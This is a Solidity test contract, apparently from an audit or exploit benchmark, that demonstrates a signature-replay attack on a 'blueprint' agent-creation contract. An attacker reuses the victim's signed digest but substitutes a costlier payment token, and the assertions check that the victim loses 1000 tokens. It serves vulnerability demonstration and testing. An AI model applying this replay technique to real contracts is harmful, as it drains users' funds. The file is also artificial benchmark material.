// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L09b1_r2 is ExhibitHarness {
    MockERC20 private highToken;
    MockERC20 private lowToken;
    address private victim;
    address private attacker;
    uint256 private constant PK = 0xA11CE;

    function _setupPaymentTokens() private {
        highToken = new MockERC20();
        lowToken = new MockERC20();

        blueprint.addPaymentAddress(address(lowToken));
        blueprint.addPaymentAddress(address(highToken));
        blueprint.setCreateAgentTokenCost(address(lowToken), 100e18);
        blueprint.setCreateAgentTokenCost(address(highToken), 1000e18);

        highToken.mint(victim, 1000e18);
        lowToken.mint(victim, 100e18);

        vm.startPrank(victim);
        highToken.approve(address(blueprint), type(uint256).max);
        lowToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function _register() private {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(highToken));
    }

    // Interleaved legitimate victim transaction: victim creates an agent with the
    // cheap whitelisted token on a different project, as normal use.
    function _victimLegitTx() private {
        bytes32 pid2 = keccak256("victim-legit-project");
        vm.prank(victim);
        blueprint.createAgentWithToken(pid2, "legitProposal", address(0), "app.crestal.network", address(lowToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("victim_loss_amount", 1000e18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);
        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);

        victim = vm.addr(PK);
        attacker = address(0xB0B);

        _setupPaymentTokens();
        _register();

        // Victim's legitimate activity interleaved before the attack.
        _victimLegitTx();

        bytes32 pid = keccak256("exploit-project");
        string memory prop = "base64Proposal";
        string memory url = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeBal = highToken.balanceOf(victim);

        // Attacker replays the victim's signature but substitutes the highest-cost token.
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, prop, address(0), url, address(highToken), sig);

        assertEq(highToken.balanceOf(victim), beforeBal - 1000e18, "victim did not pay high cost");
        assertEq(
            highToken.balanceOf(blueprint.feeCollectionWalletAddress()),
            1000e18,
            "fee wallet did not receive"
        );
    }
}

